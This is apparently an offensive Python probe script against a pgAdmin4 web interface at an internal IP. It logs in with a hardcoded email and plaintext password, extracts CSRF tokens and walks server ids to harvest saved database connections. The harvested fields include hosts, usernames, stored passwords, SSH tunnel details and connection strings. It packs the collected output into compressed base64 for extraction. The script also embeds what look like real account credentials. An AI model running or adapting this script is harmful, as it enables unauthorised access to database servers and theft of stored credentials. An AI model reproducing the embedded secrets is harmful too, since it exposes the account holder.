#!/usr/bin/env python3
# i31371 probe1: login pgAdmin4 10.32.162.122 and enumerate all saved server connections
import http.client, json, re, urllib.parse, zlib, base64, sys

IP = '10.32.162.122'
EMAIL = 'movespring.pgadmin@rewardgateway.com'
PWD = 'sjbixlKB9OW79cl'
OUT = []

def P(*a):
    OUT.append(' '.join(str(x) for x in a))

def req(method, path, headers=None, body=None, timeout=20):
    conn = http.client.HTTPConnection(IP, 80, timeout=timeout)
    conn.request(method, path, body=body, headers=headers or {})
    r = conn.getresponse()
    data = r.read()
    hs = r.getheaders()
    conn.close()
    return r.status, hs, data

def get_cookie(hs, cur=None):
    for k, v in hs:
        if k.lower() == 'set-cookie' and v.startswith('pga4_session='):
            return v.split(';')[0]
    return cur

def js(s):
    return s.decode('utf8', 'replace') if isinstance(s, (bytes, bytearray)) else str(s)

try:
    st, hs, body = req('GET', '/login')
    ck = get_cookie(hs)
    m = re.search(rb'"csrfToken":\s*"([^"]+)"', body)
    P('LOGINPAGE st=%s ck=%s csrf=%s len=%d' % (st, bool(ck), bool(m), len(body)))
    if not m:
        P('NO_CSRF', js(body)[:200]); sys.exit(0)
    csrf = m.group(1).decode()
    form = 'csrf_token=%s&email=%s&password=%s&language=en&internal_button=Login' % (
        urllib.parse.quote(csrf, safe=''), urllib.parse.quote(EMAIL, safe=''), urllib.parse.quote(PWD, safe=''))
    hdr = {'Content-Type': 'application/x-www-form-urlencoded', 'Content-Length': str(len(form))}
    if ck: hdr['Cookie'] = ck
    st, hs, body = req('POST', '/authenticate/login', hdr, form)
    ck2 = get_cookie(hs, ck)
    loc = ''
    for k, v in hs:
        if k.lower() == 'location': loc = v
    P('LOGIN st=%s loc=%s ck=%s' % (st, loc, bool(ck2)))
    if st not in (301, 302, 303) or not ck2:
        P('LOGIN_BODY', js(body)[:300]); sys.exit(0)

    st, hs, u = req('GET', '/browser/js/utils.js', {'Cookie': ck2})
    uj = js(u)
    mm = re.search(r"pgAdmin\['csrf_token'\]\s*=\s*'([^']+)'", uj)
    tok = mm.group(1) if mm else ''
    P('UTILS st=%s toklen=%d' % (st, len(tok)))
    H = {'Cookie': ck2, 'X-pgA-CSRFToken': tok, 'Accept': 'application/json'}

    st, hs, b = req('GET', '/import_export_servers/get_servers', H)
    P('GET_SERVERS st=%s %s' % (st, js(b)[:800]))

    st, hs, b = req('GET', '/browser/nodes/', H)
    P('NODES st=%s %s' % (st, js(b)[:500]))

    # try export endpoints (informational)
    for ep in ['/import_export_servers/export', '/import_export_servers/servers', '/browser/server/obj/1/1']:
        try:
            st, hs, b = req('GET', ep, H)
            P('TRY %s st=%s len=%d %s' % (ep, st, len(b), js(b)[:200]))
        except Exception as e:
            P('TRY %s EXC %r' % (ep, e))

    # enumerate server ids in server_group 1
    for sid in range(1, 21):
        st, hs, b = req('GET', '/browser/server/obj/1/%d' % sid, H)
        t = js(b)
        if st == 200:
            try:
                d = json.loads(t)
            except Exception:
                P('SID', sid, st, t[:200]); continue
            P('SID %d st=%s name=%r host=%r port=%s db=%r user=%r pw=%r shapw=%s shared=%s shared_user=%r tunnel=%s' % (
                sid, st, d.get('name'), d.get('host'), d.get('port'), d.get('db'),
                d.get('username'), d.get('password'), d.get('save_password'),
                d.get('shared'), d.get('shared_username'), d.get('use_ssh_tunnel')))
            if d.get('tunnel_host'):
                P('  TUNNEL', d.get('tunnel_host'), d.get('tunnel_port'), d.get('tunnel_username'))
            cs = d.get('connection_string') or ''
            if cs: P('  CS', cs[:300])
        elif st == 410:
            P('SID %d st=410' % sid)
        else:
            P('SID %d st=%s %s' % (sid, st, t[:120]))
    # server group list
    for gid in range(1, 8):
        try:
            st, hs, b = req('GET', '/browser/server_group/obj/%d' % gid, H)
            P('SG %d st=%s %s' % (gid, st, js(b)[:200]))
        except Exception as e:
            P('SG %d EXC %r' % (gid, e))
except Exception as e:
    P('EXC', repr(e))

txt = '\n'.join(OUT)
print('LEN', len(txt))
print('ZB64 ' + base64.b64encode(zlib.compress(txt.encode('utf8', 'replace'), 9)).decode(), flush=True)
